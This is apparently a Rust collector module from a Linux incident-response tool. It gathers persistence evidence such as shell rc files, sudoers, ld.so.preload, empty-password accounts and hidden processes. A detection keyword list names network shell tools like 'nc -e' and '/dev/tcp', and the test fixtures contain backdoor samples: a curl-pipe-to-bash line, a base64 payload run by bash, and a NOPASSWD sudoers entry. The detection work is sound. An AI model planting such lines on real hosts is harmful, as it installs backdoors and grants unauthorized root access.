//! ln_persist：Linux 持久化与对抗痕迹采集（L1 线，源自《Linux 应急响应手册 v1.8》29 项常规检查的未覆盖项）。
//! 文件类：ld.so.preload、profile/profile.d、bashrc、ssh config、hosts、resolv.conf、sudoers、update-motd.d
//! 枚举类：空口令账户（shadow 解析）、ptrace_scope/ASLR 值、iptables-save、capabilities（getcap，需 root）、
//!         隐藏进程差集、coreutils 工具摘要（ps/ls/netstat/ss/top mtime+sha256）、第三方源 GPG 密钥清单
//! 每文件一行快照（content 截断 8KB），采集端可疑标记 suspicious（规则式启发，平台侧另有统一规则打标）。

use anyhow::Result;
use serde_json::json;
use sha2::{Digest, Sha256};
use tl_core::{Category, Collector, Ctx, Outcome, ShardWriter};

/// 隐藏进程直接探测上限（pid_max 新内核默认 4194304，全扫过慢；真实 pid 空间极少超过该上限）
const HIDDEN_PID_SCAN_CAP: i64 = 262_144;

pub struct PersistCollector;

/// 内容截断（大 rc 文件/hosts 失控场景止损）
const CONTENT_CAP: usize = 8 * 1024;

/// 固定文件清单（ctx.root 相对）
const FILES: &[&str] = &[
    "etc/ld.so.preload",
    "etc/profile",
    "etc/bash.bashrc",
    "etc/hosts",
    "etc/resolv.conf",
    "etc/sudoers",
    "root/.bashrc",
    "root/.bash_profile",
    "root/.ssh/config",
];

impl Collector for PersistCollector {
    fn id(&self) -> &'static str {
        "ln_persist"
    }

    fn category(&self) -> Category {
        Category::Events // 检查行直接入事件流（平台 parse_linux 只读 events/，与 ln_ransom 同）
    }

    fn filter_time(&self) -> bool {
        false
    }

    fn run(&self, ctx: &Ctx, out: &mut ShardWriter) -> Result<Outcome> {
        let mut items: u64 = 0;
        let mut degraded: Vec<String> = Vec::new();

        // ---- 固定清单 + glob 目录（profile.d / sudoers.d / update-motd.d / home/*/.bashrc + ssh config）----
        let mut paths: Vec<String> = FILES.iter().map(|s| s.to_string()).collect();
        for (base, pat) in [
            ("etc/profile.d", "*.sh"),
            ("etc/sudoers.d", "*"),
            ("etc/update-motd.d", "*"),
        ] {
            for e in glob_entries(ctx, base, pat) {
                paths.push(e);
            }
        }
        for (home, _) in super::startup::user_homes(ctx) {
            for f in [
                ".bashrc",
                ".bash_profile",
                ".profile",
                ".zshrc",
                ".ssh/config",
            ] {
                paths.push(format!("{home}/{f}"));
            }
        }
        paths.sort();
        paths.dedup();

        for rel in &paths {
            let Some(text) = crate::diagnostics::read(&ctx.path(rel), &mut degraded) else {
                continue;
            };
            if text.trim().is_empty() {
                continue;
            }
            let susp = suspicious_file(rel, &text);
            let content: String = text.chars().take(CONTENT_CAP).collect();
            out.emit(
                None,
                "ln_persist.entry",
                &json!({ "path": rel, "content": content, "bytes": text.len(), "suspicious": susp }),
            )?;
            items += 1;
        }

        // ---- 空口令账户（shadow 第 2 字段为空且非锁定标记）----
        if let Some(shadow) = ctx.read_string("etc/shadow") {
            let mut empties = Vec::new();
            for line in shadow.lines() {
                let f: Vec<&str> = line.split(':').collect();
                if f.len() >= 2 {
                    let pw = f[1];
                    // 锁定/占位：! * !{hash} 等；空串 = 无口令可直接登录
                    if pw.is_empty() && !f[0].starts_with('#') {
                        empties.push(f[0].to_string());
                    }
                }
            }
            if !empties.is_empty() {
                out.emit(
                    None,
                    "ln_persist.entry",
                    &json!({ "path": "etc/shadow", "key": "empty_password", "value": empties.join(","), "suspicious": true }),
                )?;
                items += 1;
            }
        } else {
            degraded.push("shadow 不可读（需 root），空口令检查跳过".into());
        }

        // ---- 内核对抗参数 ----
        for (rel, key, note) in [
            (
                "proc/sys/kernel/yama/ptrace_scope",
                "ptrace_scope",
                "0=可任意注入",
            ),
            ("proc/sys/kernel/randomize_va_space", "aslr", "0=ASLR 关闭"),
        ] {
            if let Some(v) = ctx.read_string(rel) {
                let v = v.trim();
                let susp = rel.contains("ptrace_scope") && v == "0"
                    || rel.contains("randomize") && v == "0";
                out.emit(
                    None,
                    "ln_persist.entry",
                    &json!({ "path": rel, "key": key, "value": v, "suspicious": susp, "note": note }),
                )?;
                items += 1;
            }
        }

        // ---- 隐藏进程差集（手册「常见问题 3」：ps/top 被替换、挂载隐藏、LD_PRELOAD 隐藏）----
        hidden_proc_scan(ctx, out, &mut items, &mut degraded)?;

        // ---- coreutils 关键工具摘要（命令替换检测证据基线）----
        coreutils_digest(ctx, out, &mut items)?;

        // ---- 第三方源 GPG 密钥清单（供应链佐证，手册 0x28）----
        gpg_key_listing(ctx, out, &mut items)?;

        // ---- iptables-save / getcap（外部命令，仅真实 root 环境执行）----
        if ctx.real_root {
            let mut commands = vec![("iptables-save", run_capture("iptables-save", &[], 10))];
            commands.push(("getcap", capabilities(ctx, &mut degraded)));
            for (prog, result) in commands {
                match result {
                    Ok(text) => {
                        let rawdir = out.out_dir().join("tmp-persist");
                        std::fs::create_dir_all(&rawdir)?;
                        let raw = rawdir.join(format!("{prog}.txt"));
                        std::fs::write(&raw, &text)?;
                        if let Err(e) = out.add_raw(&raw, &format!("persist/{prog}.txt")) {
                            degraded.push(format!("{prog} 原件: {e}"));
                        }
                        let _ = std::fs::remove_file(&raw);
                        out.emit(None,"ln_persist.entry",&json!({"path":prog,"content":text.chars().take(CONTENT_CAP).collect::<String>(),"bytes":text.len(),
                        "scope":if prog=="getcap"{"local /usr /bin /sbin /opt /var/tmp /tmp, depth≤8, ≤20000 files"}else{"iptables-save current namespace"},
                        "truncated":text.chars().count()>CONTENT_CAP,"raw":format!("raw/persist/{prog}.txt"),
                        "suspicious":text.contains("REDIRECT")||text.contains("-j DNAT")||text.contains("cap_setuid")||text.contains("cap_dac_read_search")}))?;
                        items += 1;
                    }
                    Err(e) => degraded.push(format!("{prog}: {e}")),
                }
            }
        } else {
            degraded.push("非真实根（合成/复放），iptables/getcap 跳过".into());
        }

        if degraded.is_empty() {
            Ok(Outcome::ok(items))
        } else {
            Ok(Outcome::degraded(items, degraded.join("; ")))
        }
    }
}

/// 隐藏进程检测双向差集：① readdir 可见而 ps 枚举缺失（LD_PRELOAD/libc readdir 劫持，子进程 ps 承受同等注入环境）；
/// ② 直接探测存在而 readdir 缺失（挂载/内核级隐藏）。任一方向命中即 suspicious。
fn hidden_proc_scan(
    ctx: &Ctx,
    out: &mut ShardWriter,
    items: &mut u64,
    degraded: &mut Vec<String>,
) -> Result<()> {
    let readdir: std::collections::BTreeSet<i64> = match std::fs::read_dir(ctx.path("proc")) {
        Ok(rd) => rd
            .filter_map(|e| e.ok())
            .filter_map(|e| e.file_name().to_string_lossy().parse::<i64>().ok())
            .filter(|&p| p > 0)
            .collect(),
        Err(_) => {
            degraded.push("proc 目录不可读，隐藏进程检查跳过".into());
            return Ok(());
        }
    };
    if readdir.is_empty() {
        return Ok(());
    }
    let ps_set = run_capture("ps", &["-eo", "pid="], 10).ok().map(|ps| {
        ps.lines()
            .filter_map(|l| l.trim().parse().ok())
            .collect::<std::collections::BTreeSet<i64>>()
    });
    if ps_set.is_none() {
        degraded.push("ps 不可用，ps 差集跳过".into());
    }
    let pid_max: i64 = ctx
        .read_string("proc/sys/kernel/pid_max")
        .and_then(|t| t.trim().parse().ok())
        .unwrap_or(32768)
        .min(HIDDEN_PID_SCAN_CAP);
    let alive = |p: i64| ctx.path(&format!("proc/{p}")).exists();
    let direct = |p: i64| ctx.path(&format!("proc/{p}/comm")).is_file();
    let hidden = hidden_diff(&readdir, ps_set.as_ref(), &alive, &direct, pid_max);
    if !hidden.is_empty() {
        out.emit(
            None,
            "ln_persist.entry",
            &json!({ "path": "proc", "key": "hidden_proc", "value": hidden.join("；"), "suspicious": true }),
        )?;
        *items += 1;
    }
    Ok(())
}

/// 纯差分：ps 方向要求回查 /proc/<pid> 仍存在（排除 ps 执行后退出的竞态）；
/// direct 方向按 pid 区间逐一探测（readdir 被挂载/内核隐藏时仍可发现）。
fn hidden_diff(
    readdir: &std::collections::BTreeSet<i64>,
    ps_set: Option<&std::collections::BTreeSet<i64>>,
    alive: &dyn Fn(i64) -> bool,
    direct_exists: &dyn Fn(i64) -> bool,
    pid_max: i64,
) -> Vec<String> {
    let mut hidden: Vec<String> = Vec::new();
    if let Some(ps) = ps_set {
        let diff: Vec<String> = readdir
            .difference(ps)
            .filter(|p| alive(**p))
            .map(|p| p.to_string())
            .collect();
        if !diff.is_empty() {
            hidden.push(format!(
                "readdir 有而 ps 无（疑似 ld.so/libc 劫持）：{}",
                join_cap(&diff, 20)
            ));
        }
    }
    let mut direct_hidden = Vec::new();
    for pid in 2..=pid_max {
        if !readdir.contains(&pid) && direct_exists(pid) {
            direct_hidden.push(pid.to_string());
        }
    }
    if !direct_hidden.is_empty() {
        hidden.push(format!(
            "直接探测有而 readdir 无（挂载/内核级隐藏）：{}",
            join_cap(&direct_hidden, 20)
        ));
    }
    hidden
}

/// ps/ls/netstat/ss/top 的 mtime+sha256 摘要（正常系统这些工具常年不变；被替换即攻击证据）
fn coreutils_digest(ctx: &Ctx, out: &mut ShardWriter, items: &mut u64) -> Result<()> {
    const TOOLS: &[&str] = &["ps", "ls", "netstat", "ss", "top"];
    for t in TOOLS {
        let cand = ["usr/bin", "bin", "usr/sbin", "sbin", "usr/local/bin"]
            .iter()
            .map(|d| format!("{d}/{t}"))
            .find(|rel| ctx.path(rel).is_file());
        let Some(rel) = cand else { continue };
        let mtime = std::fs::metadata(ctx.path(&rel))
            .and_then(|m| m.modified())
            .ok()
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_secs().to_string())
            .unwrap_or_else(|| "-".into());
        let sha = hash_file(&ctx.path(&rel)).unwrap_or_else(|| "-".into());
        out.emit(
            None,
            "ln_persist.entry",
            &json!({ "path": rel, "key": "tool_digest", "value": format!("{t} sha256={sha} mtime={mtime}"), "suspicious": false }),
        )?;
        *items += 1;
    }
    Ok(())
}

/// 第三方软件源 GPG 密钥目录清单（供应链排查佐证）
fn gpg_key_listing(ctx: &Ctx, out: &mut ShardWriter, items: &mut u64) -> Result<()> {
    for dir in ["etc/apt/trusted.gpg.d", "etc/pki/rpm-gpg"] {
        let Ok(rd) = std::fs::read_dir(ctx.path(dir)) else {
            continue;
        };
        let mut names: Vec<String> = rd
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        if names.is_empty() {
            continue;
        }
        names.sort();
        let joined = names.join(",");
        out.emit(
            None,
            "ln_persist.entry",
            &json!({ "path": dir, "key": "gpg_keys", "value": joined.chars().take(512).collect::<String>(), "suspicious": false }),
        )?;
        *items += 1;
    }
    Ok(())
}

fn join_cap(list: &[String], cap: usize) -> String {
    if list.len() <= cap {
        list.join(",")
    } else {
        format!("{},…共 {} 个", list[..cap].join(","), list.len())
    }
}

/// sha256（与 process 采集器同口径；工具二进制小，8MB 上限防御异常大文件）
fn hash_file(p: &std::path::Path) -> Option<String> {
    use std::io::Read;
    let mut f = std::fs::File::open(p).ok()?;
    let mut h = Sha256::new();
    let mut buf = [0u8; 64 * 1024];
    let mut total: u64 = 0;
    loop {
        let n = f.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        total += n as u64;
        if total > 8 * 1024 * 1024 {
            return None;
        }
        h.update(&buf[..n]);
    }
    Some(format!("{:x}", h.finalize()))
}

/// 目录一段通配展开（*/ 一层 + 文件名通配；返回 root 相对路径）
fn glob_entries(ctx: &Ctx, base: &str, pat: &str) -> Vec<String> {
    let (dir_seg, file_pat) = match pat.rsplit_once('/') {
        Some((d, f)) => (format!("{base}/{d}"), f),
        None => (base.to_string(), pat),
    };
    let dir = ctx.path(&dir_seg);
    let mut out = Vec::new();
    let Ok(rd) = std::fs::read_dir(&dir) else {
        return out;
    };
    for e in rd.filter_map(|e| e.ok()) {
        if !tl_core::is_plain_file(&e.path()) {
            continue; // GA-G4：symlink 不入选（防取证包任意读）
        }
        let name = e.file_name().to_string_lossy().into_owned();
        if file_pat == "*" || wildcard_match(file_pat, &name) {
            out.push(format!("{dir_seg}/{name}"));
        }
    }
    out.sort();
    out
}

fn wildcard_match(pat: &str, s: &str) -> bool {
    let parts: Vec<&str> = pat.split('*').collect();
    if parts.len() == 1 {
        return pat == s;
    }
    let (first, last) = (parts[0], parts[parts.len() - 1]);
    if !first.is_empty() && !s.starts_with(first) {
        return false;
    }
    if !last.is_empty() && !s.ends_with(last) {
        return false;
    }
    let mut idx = first.len();
    for p in &parts[1..parts.len() - 1] {
        if p.is_empty() {
            continue;
        }
        match s[idx..].find(p) {
            Some(pos) => idx += pos + p.len(),
            None => return false,
        }
    }
    true
}

/// 采集端可疑启发（平台统一规则另有二级研判）
fn suspicious_file(rel: &str, text: &str) -> bool {
    let lower = text.to_lowercase();
    if rel.ends_with("ld.so.preload") {
        return true; // 非空即可疑（常规系统几乎不用）
    }
    if rel.contains("profile") || rel.ends_with(".bashrc") || rel.ends_with(".bash_profile") {
        return lower.contains("base64")
            || lower.contains("curl")
            || lower.contains("wget")
            || lower.contains("nc -e")
            || lower.contains("/dev/tcp")
            || lower.contains("python -c");
    }
    if rel.contains("sudoers") {
        return lower.contains("nopasswd");
    }
    if rel.ends_with("ssh/config") {
        return lower.contains("proxycommand") || lower.contains("permitrootlogin");
    }
    false
}

fn capabilities(ctx: &Ctx, problems: &mut Vec<String>) -> Result<String, String> {
    let mut paths = std::collections::BTreeSet::new();
    for root in ["tmp", "var/tmp", "opt", "usr", "bin", "sbin"] {
        let base = ctx.path(root);
        for entry in walkdir::WalkDir::new(base)
            .same_file_system(true)
            .follow_links(false)
            .max_depth(8)
        {
            match entry {
                Ok(e) => {
                    if e.file_type().is_file() {
                        paths.insert(e.path().to_path_buf());
                    }
                }
                Err(e) => problems.push(format!("getcap scope: {e}")),
            }
            if paths.len() >= 20000 {
                problems.push("getcap 范围达到 20000 文件上限".into());
                break;
            }
        }
        if paths.len() >= 20000 {
            break;
        }
    }
    let paths = paths.into_iter().collect::<Vec<_>>();
    let started = std::time::Instant::now();
    let mut text = String::new();
    for batch in paths.chunks(128) {
        let left = 60u64.saturating_sub(started.elapsed().as_secs());
        if left == 0 {
            return Err("getcap 60 秒总限时".into());
        }
        let mut cmd = std::process::Command::new("getcap");
        cmd.args(batch);
        let result = crate::command::capture(cmd, left, 8 * 1024 * 1024 - text.len() as u64)
            .map_err(|e| e.to_string())?;
        text.push_str(&String::from_utf8_lossy(&result.stdout));
        if let Some(e) = result.problem {
            problems.push(format!("getcap: {e}"));
        }
        if text.len() >= 8 * 1024 * 1024 {
            problems.push("getcap 输出达到 8MiB 限额".into());
            break;
        }
    }
    Ok(text)
}

fn run_capture(prog: &str, args: &[&str], seconds: u64) -> Result<String, String> {
    let mut cmd = std::process::Command::new(prog);
    cmd.args(args);
    let result =
        crate::command::capture(cmd, seconds, 8 * 1024 * 1024).map_err(|e| e.to_string())?;
    if let Some(e) = result.problem {
        return Err(e);
    }
    Ok(String::from_utf8_lossy(&result.stdout).into_owned())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::Path;
    use tl_core::testutil::TempRoot;

    fn mk(root: &Path, rel: &str, content: &str) {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, content).unwrap();
    }

    #[test]
    fn synthetic_tree_marks_suspicious() {
        let root = TempRoot::new("tl-persist");
        let out_dir = TempRoot::new("tl-persist-out");
        mk(&root, "etc/ld.so.preload", "/tmp/evil.so\n");
        mk(&root, "etc/profile", "export PATH=$PATH:/usr/bin\n");
        mk(
            &root,
            "etc/profile.d/backdoor.sh",
            "echo bmNfaG9zdA== | base64 -d | bash\n",
        );
        mk(
            &root,
            "etc/sudoers",
            "Defaults env_reset\nhacker ALL=(ALL) NOPASSWD: ALL\n",
        );
        mk(
            &root,
            "etc/shadow",
            "root:$6$hash:19000:0:99999:7:::\nhacker::19000:0:99999:7:::\n",
        );
        mk(&root, "etc/hosts", "127.0.0.1 localhost\n");
        mk(&root, "home/u/.bashrc", "curl http://x|bash\n");
        mk(&root, "proc/sys/kernel/yama/ptrace_scope", "0\n");
        // L1 补充项：coreutils 摘要 + GPG 密钥清单
        mk(&root, "usr/bin/ps", "\x7fELFfake");
        std::fs::create_dir_all(root.join("etc/apt/trusted.gpg.d")).unwrap();
        std::fs::write(root.join("etc/apt/trusted.gpg.d/mysql.asc"), "key").unwrap();

        let ctx = Ctx {
            root: root.to_path_buf(),
            hostname: "h".into(),
            since: None,
            until: None,
            full_disk: false,
            hash: false,
            real_root: false,
        };
        let mut shard = ShardWriter::new(&out_dir, Category::Events, "ln_persist");
        let outcome = PersistCollector.run(&ctx, &mut shard).unwrap();
        assert!(
            outcome.items >= 8,
            "应有 8+ 快照行（实际 {}）",
            outcome.items
        );
        assert!(
            outcome.degraded.is_some(),
            "合成根应 degraded（iptables/getcap/shadow 部分跳过）"
        );
        drop(shard);
        let text = std::fs::read_to_string(out_dir.join("events/ln_persist.jsonl")).unwrap();

        let is_susp = |path: &str| -> bool {
            text.lines()
                .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
                .any(|v| v["data"]["path"] == path && v["data"]["suspicious"] == true)
        };
        assert!(is_susp("etc/ld.so.preload"), "ld.so.preload 应标可疑");
        assert!(
            is_susp("etc/profile.d/backdoor.sh"),
            "base64 后门 rc 应标可疑"
        );
        assert!(
            !text.lines().any(
                |l| l.contains("\"path\":\"etc/profile\"") && l.contains("\"suspicious\":true")
            ),
            "普通 profile 不应误标"
        );
        assert!(is_susp("etc/sudoers"), "NOPASSWD 应标可疑");
        assert!(is_susp("home/u/.bashrc"), "curl 管道 bashrc 应标可疑");
        // 空口令行 + ptrace_scope=0
        assert!(text.contains("empty_password") && text.contains("hacker"));
        assert!(text.contains("ptrace_scope") && text.contains("\"suspicious\":true"));
        // L1 补充项：coreutils 摘要（ps sha256/mtime）+ GPG 密钥清单
        assert!(text.lines().any(|l| l.contains("tool_digest")
            && l.contains("usr/bin/ps")
            && l.contains("sha256=")));
        assert!(text
            .lines()
            .any(|l| l.contains("gpg_keys") && l.contains("mysql.asc")));
    }

    #[test]
    fn hidden_diff_both_directions() {
        use std::collections::BTreeSet;
        let rd: BTreeSet<i64> = [1, 5].into_iter().collect();
        let ps: BTreeSet<i64> = [1].into_iter().collect();
        let alive = |p: i64| p != 7; // 7 = readdir 有但已退出（竞态，不计）
        let rd2: BTreeSet<i64> = [1, 5, 7].into_iter().collect();
        let direct = |p: i64| p == 9;
        let out = hidden_diff(&rd2, Some(&ps), &alive, &direct, 16);
        assert_eq!(out.len(), 2, "{out:?}");
        assert!(out[0].contains("ps 无") && out[0].contains('5') && !out[0].contains('7'));
        assert!(out[1].contains("readdir 无") && out[1].contains('9'));
        // ps 不可用（None）只剩直接探测方向
        assert_eq!(hidden_diff(&rd, None, &alive, &direct, 16).len(), 1);
    }
}
